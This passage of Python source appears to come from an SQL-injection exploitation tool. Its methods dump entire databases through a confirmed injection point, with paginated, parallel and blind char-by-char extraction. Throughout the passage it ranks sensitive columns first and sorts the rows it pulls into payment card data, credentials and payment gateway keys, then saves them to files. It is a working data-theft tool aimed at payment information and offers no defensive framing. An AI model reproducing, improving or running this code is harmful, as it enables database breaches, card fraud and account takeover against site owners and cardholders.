    def save_dump(self, dump: DumpedData, prefix: str = "") -> Dict[str, str]:
        """Save dumped data to files.
        
        Args:
            dump: DumpedData to save
            prefix: Optional filename prefix
            
        Returns:
            Dict of {type: filepath} for saved files
        """
        saved = {}
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        domain = re.sub(r'[^\w]', '_', dump.url.split("/")[2] if "/" in dump.url else "unknown")
        base_name = f"{prefix}{domain}_{timestamp}" if prefix else f"{domain}_{timestamp}"
        
        # Save card data
        if dump.card_data:
            filepath = os.path.join(self.output_dir, f"{base_name}_cards.json")
            with open(filepath, "w") as f:
                json.dump({
                    "source": dump.url,
                    "dbms": dump.dbms,
                    "database": dump.database,
                    "timestamp": dump.timestamp,
                    "count": len(dump.card_data),
                    "data": dump.card_data,
                }, f, indent=2)
            saved["cards"] = filepath
            logger.info(f"Saved {len(dump.card_data)} card entries to {filepath}")
        
        # Save credentials
        if dump.credentials:
            filepath = os.path.join(self.output_dir, f"{base_name}_creds.json")
            with open(filepath, "w") as f:
                json.dump({
                    "source": dump.url,
                    "dbms": dump.dbms,
                    "database": dump.database,
                    "timestamp": dump.timestamp,
                    "count": len(dump.credentials),
                    "data": dump.credentials,
                }, f, indent=2)
            saved["credentials"] = filepath
        
        # Save gateway keys
        if dump.gateway_keys:
            filepath = os.path.join(self.output_dir, f"{base_name}_keys.json")
            with open(filepath, "w") as f:
                json.dump({
                    "source": dump.url,
                    "dbms": dump.dbms,
                    "database": dump.database,
                    "timestamp": dump.timestamp,
                    "count": len(dump.gateway_keys),
                    "data": dump.gateway_keys,
                }, f, indent=2)
            saved["gateway_keys"] = filepath
        
        # Save all data as CSV
        if dump.data:
            filepath = os.path.join(self.output_dir, f"{base_name}_full.csv")
            # Collect all unique column names across all tables first
            all_fields = ["_table"]
            for table, rows in dump.data.items():
                for row in rows:
                    for key in row:
                        if key not in all_fields:
                            all_fields.append(key)
            with open(filepath, "w", newline="") as f:
                writer = csv.DictWriter(f, fieldnames=all_fields,
                                         restval="", extrasaction="ignore")
                writer.writeheader()
                for table, rows in dump.data.items():
                    for row in rows:
                        row_with_table = {"_table": table, **row}
                        writer.writerow(row_with_table)
            saved["full_csv"] = filepath
        
        # Save raw DIOS dump
        if dump.raw_dumps:
            filepath = os.path.join(self.output_dir, f"{base_name}_dios.txt")
            with open(filepath, "w") as f:
                f.write("\n\n---\n\n".join(dump.raw_dumps))
            saved["dios"] = filepath
        
        # Save schema
        if dump.tables:
            filepath = os.path.join(self.output_dir, f"{base_name}_schema.json")
            with open(filepath, "w") as f:
                json.dump({
                    "source": dump.url,
                    "dbms": dump.dbms,
                    "database": dump.database,
                    "tables": dump.tables,
                }, f, indent=2)
            saved["schema"] = filepath
        
        return saved

    # ==================== FULL DATABASE DUMP (v4.1) ====================

    # Junk tables to skip in full-DB mode (CMS boilerplate, logs, sessions)
    _FULL_DUMP_SKIP = {
        "log", "logs", "event_log", "activity_log", "audit_log",
        "sessions", "session", "cache", "cache_data", "cache_tags",
        "migrations", "schema_migrations", "django_migrations",
        "queue", "failed_jobs", "jobs", "job_batches",
        "watchdog", "batch", "semaphore", "flood",
        "cron", "drupal_install_test", "router",
        "search_index", "search_dataset", "search_total",
        "sequences", "accesslog", "block_content",
    }

    async def full_database_dump(
        self,
        sqli: SQLiResult,
        session: aiohttp.ClientSession,
        max_tables: int = 100,
        max_rows_per_table: int = 50000,
        page_size: int = 500,
        time_budget: int = 600,
        skip_junk: bool = True,
        parallel_tables: int = 3,
    ) -> DumpedData:
        """
        Dump the ENTIRE database — every table, every column, every row.
        
        Unlike targeted_dump (which only extracts card/payment tables),
        this extracts everything for full forensic export.
        
        Uses paginated extraction (LIMIT/OFFSET chunks) for large tables.
        v7.0 D.3: Tables are dumped in parallel (bounded by parallel_tables).
        
        Args:
            sqli: Confirmed SQLi vulnerability
            session: aiohttp session
            max_tables: Maximum tables to dump
            max_rows_per_table: Max rows per table (0=unlimited)
            page_size: Rows per extraction chunk
            time_budget: Total time budget in seconds
            skip_junk: Skip known junk tables (logs/sessions/cache)
            parallel_tables: Max tables to dump concurrently (v7.0 D.3)
            
        Returns:
            DumpedData with all extracted database contents
        """
        import time as _time
        _start = _time.monotonic()
        
        dump = DumpedData(
            url=sqli.url,
            dbms=sqli.dbms or "unknown",
            database=sqli.current_db or "",
        )
        
        logger.info(f"[FullDump] Starting full database dump for {sqli.url[:60]} "
                    f"(budget={time_budget}s, max_tables={max_tables}, parallel={parallel_tables})")
        
        # 1. Enumerate ALL tables
        all_tables = await self.enumerate_tables(sqli, session)
        if not all_tables:
            logger.warning(f"[FullDump] No tables found for {sqli.url}")
            return dump
        
        # 2. Filter junk tables if requested
        tables = []
        for t in all_tables:
            if skip_junk and t.lower() in self._FULL_DUMP_SKIP:
                logger.debug(f"[FullDump] Skipping junk table: {t}")
                continue
            tables.append(t)
        
        if len(tables) > max_tables:
            # Prioritize: high-value first, then alphabetical
            high_value = []
            other = []
            for t in tables:
                if self._is_target_table(t):
                    high_value.append(t)
                else:
                    other.append(t)
            tables = high_value + other[:max_tables - len(high_value)]
        
        logger.info(f"[FullDump] Dumping {len(tables)}/{len(all_tables)} tables")
        
        total_rows = 0

        # v7.0 D.3: Parallel table dumping — extract per-table logic into
        # a coroutine and run bounded concurrently with asyncio.gather.
        _table_sem = asyncio.Semaphore(parallel_tables)

        async def _dump_single_table(table: str, table_idx: int) -> Tuple[str, List[Dict], List[str], int]:
            """Dump a single table. Returns (table_name, rows, columns, row_count)."""
            async with _table_sem:
                # Check time budget
                elapsed = _time.monotonic() - _start
                if elapsed > time_budget:
                    return (table, [], [], 0)

                # 3a. Enumerate columns
                columns = await self.enumerate_columns(sqli, table, session)
                if not columns:
                    logger.debug(f"[FullDump] No columns for {table}, skipping")
                    return (table, [], [], 0)

                # v7.0 D.4: Smart column selection — prioritize sensitive columns
                extract_cols = self._prioritize_columns(columns)

                # 3b. Paginated extraction
                table_rows = []
                offset = 0
                empty_pages = 0

                while True:
                    if max_rows_per_table and len(table_rows) >= max_rows_per_table:
                        logger.info(f"[FullDump] {table}: hit row limit ({max_rows_per_table})")
                        break

                    # Check time budget per-page too
                    if _time.monotonic() - _start > time_budget:
                        break

                    remaining = page_size
                    if max_rows_per_table:
                        remaining = min(remaining, max_rows_per_table - len(table_rows))

                    page_rows = await self.extract_data(
                        sqli, table, extract_cols, session, limit=remaining,
                        offset=offset  # v7.2 D9: Pass offset for proper pagination
                    )

                    if not page_rows:
                        empty_pages += 1
                        if empty_pages >= 2:
                            break
                        offset += remaining  # Advance offset to avoid re-reading same empty page
                        continue

                    empty_pages = 0  # Reset on successful data retrieval

                    # Deduplicate: check if we got the same rows as last page
                    if table_rows and page_rows:
                        _prev_last = str(table_rows[-1])
                        new_first = str(page_rows[0])
                        # If last row from prev page == first row of new page, pagination is looping
                        if new_first == _prev_last:
                            logger.debug(f"[FullDump] {table}: pagination loop at row {offset}")
                            break

                    table_rows.extend(page_rows)
                    offset += len(page_rows)

                    if len(page_rows) < remaining:
                        break

                    await asyncio.sleep(0.05)

                return (table, table_rows, columns, len(table_rows))

        # Launch all table dumps concurrently (bounded by semaphore)
        tasks = [
            _dump_single_table(table, idx)
            for idx, table in enumerate(tables, 1)
        ]
        table_results = await asyncio.gather(*tasks, return_exceptions=True)

        # Process results
        for i, tr in enumerate(table_results):
            if isinstance(tr, Exception):
                logger.warning(f"[FullDump] Table dump error: {tr}")
                continue

            table_name, table_rows, columns, row_count = tr
            if columns:
                dump.tables[table_name] = columns
            if table_rows:
                dump.data[table_name] = table_rows
                total_rows += row_count

                # Categorize each row for cards/creds/keys
                for row in table_rows:
                    cat = self._categorize_row(row)
                    if cat:
                        for ctype, items in cat.items():
                            if ctype == "card_data":
                                dump.card_data.extend(items)
                            elif ctype == "credentials":
                                dump.credentials.extend(items)
                            elif ctype == "gateway_keys":
                                dump.gateway_keys.extend(items)

                logger.info(f"[FullDump] {table_name}: {row_count} rows, "
                           f"{len(columns)} cols ({i + 1}/{len(tables)}, {total_rows} total)")

        # Check if we ran out of time
        elapsed = _time.monotonic() - _start
        if elapsed > time_budget:
            remaining_tables = [t for t in tables if t not in dump.data]
            if remaining_tables:
                dump.raw_dumps.append(
                    f"=== FULL DUMP TRUNCATED (time budget {time_budget}s) ===\n"
                    f"Dumped {len(dump.data)}/{len(tables)} tables, {total_rows} total rows\n"
                    f"Remaining tables: {', '.join(remaining_tables[:20])}"
                )
        
        elapsed = _time.monotonic() - _start
        logger.info(f"[FullDump] Complete: {len(dump.data)} tables, "
                    f"{total_rows} rows in {elapsed:.0f}s")
        
        return dump

    def save_full_db_txt(self, dump: DumpedData, filepath: str) -> str:
        """
        Save the full database dump as a single consolidated text file.
        
        Format:
        ═══ DATABASE: <name> (DBMS: <type>) ═══
        Source: <url>
        Timestamp: <ts>
    
        ─── TABLE: <name> (<N> rows, <M> columns) ───
        | col1     | col2     | col3     |
        |----------|----------|----------|
        | val1     | val2     | val3     |
        ...
        
        Returns:
            Path to saved file
        """
        with open(filepath, "w", encoding="utf-8") as f:
            f.write("=" * 70 + "\n")
            f.write(f" DATABASE: {dump.database or 'unknown'} "
                    f"(DBMS: {dump.dbms})\n")
            f.write(f" Source: {dump.url}\n")
            f.write(f" Timestamp: {dump.timestamp}\n")
            
            total_tables = len(dump.data)
            total_rows = sum(len(rows) for rows in dump.data.values())
            f.write(f" Tables: {total_tables}  |  Rows: {total_rows}\n")
            f.write("=" * 70 + "\n\n")
            
            for table_name, rows in dump.data.items():
                if not rows:
                    continue
                
                columns = list(rows[0].keys())
                
                f.write("-" * 70 + "\n")
                f.write(f" TABLE: {table_name} "
                        f"({len(rows)} rows, {len(columns)} columns)\n")
                f.write("-" * 70 + "\n")
                
                # Calculate column widths (capped at 50 chars)
                widths = {}
                for col in columns:
                    max_w = len(col)
                    for row in rows[:100]:  # Sample first 100 rows for width
                        val_len = len(str(row.get(col, "")))
                        if val_len > max_w:
                            max_w = val_len
                    widths[col] = min(max_w, 50)
                
                # Header
                header = "| " + " | ".join(
                    col.ljust(widths[col])[:widths[col]] for col in columns
                ) + " |"
                f.write(header + "\n")
                f.write("|" + "|".join(
                    "-" * (widths[col] + 2) for col in columns
                ) + "|\n")
                
                # Rows
                for row in rows:
                    line_parts = []
                    for col in columns:
                        val = str(row.get(col, ""))
                        if len(val) > widths[col]:
                            val = val[:widths[col] - 1] + "…"
                        line_parts.append(val.ljust(widths[col]))
                    f.write("| " + " | ".join(line_parts) + " |\n")
                
                f.write("\n")
            
            # Schema summary at end
            f.write("=" * 70 + "\n")
            f.write(" SCHEMA SUMMARY\n")
            f.write("=" * 70 + "\n\n")
            
            for table_name, cols in dump.tables.items():
                row_count = len(dump.data.get(table_name, []))
                f.write(f"  {table_name} ({row_count} rows)\n")
                for col in cols:
                    f.write(f"    - {col}\n")
                f.write("\n")
        
        return filepath

    # ==================== BLIND DUMPING ====================

    async def blind_targeted_dump(self, sqli: SQLiResult,
                                   session: aiohttp.ClientSession,
                                   progress_callback=None) -> DumpedData:
        """Perform blind data extraction for boolean/time-based SQLi.
        
        Delegates to BlindDumper for char-by-char extraction, then converts
        the result to DumpedData for pipeline compatibility.
        
        Args:
            sqli: SQLiResult with boolean or time injection_type
            session: aiohttp session
            progress_callback: Optional async callback for progress updates
            
        Returns:
            DumpedData with extracted findings (same format as targeted_dump)
        """
        if not self.blind_dumper:
            logger.warning("Blind dumper not initialized")
            return DumpedData(url=sqli.url, dbms=sqli.dbms or "unknown")
        
        if sqli.injection_type not in ("boolean", "time", "error"):
            logger.warning(f"blind_targeted_dump called with {sqli.injection_type}, skipping")
            return DumpedData(url=sqli.url, dbms=sqli.dbms or "unknown")
        
        logger.info(f"Starting blind {sqli.injection_type} dump for {sqli.url}")
        
        blind_result = await self.blind_dumper.blind_dump(
            sqli=sqli,
            session=session,
            progress_callback=progress_callback,
        )
        
        # Convert BlindDumpResult → DumpedData for pipeline compat
        return self._convert_blind_result(blind_result)

    def _convert_blind_result(self, blind: BlindDumpResult) -> DumpedData:
        """Convert BlindDumpResult to DumpedData for compatibility."""
        dump = DumpedData(
            url=blind.url,
            dbms=blind.dbms,
            database=blind.database,
            tables=blind.tables,
            data=blind.data,
            card_data=blind.card_data,
            credentials=blind.credentials,
            gateway_keys=blind.gateway_keys,
        )
        
        # Log stats
        stats = blind.stats
        logger.info(
            f"Blind dump stats: {stats.requests_made} requests, "
            f"{stats.chars_extracted} chars, {stats.tables_found} tables, "
            f"{stats.rows_extracted} rows in {stats.elapsed:.0f}s "
            f"({stats.requests_per_sec:.1f} req/s)"
        )
        
        return dump
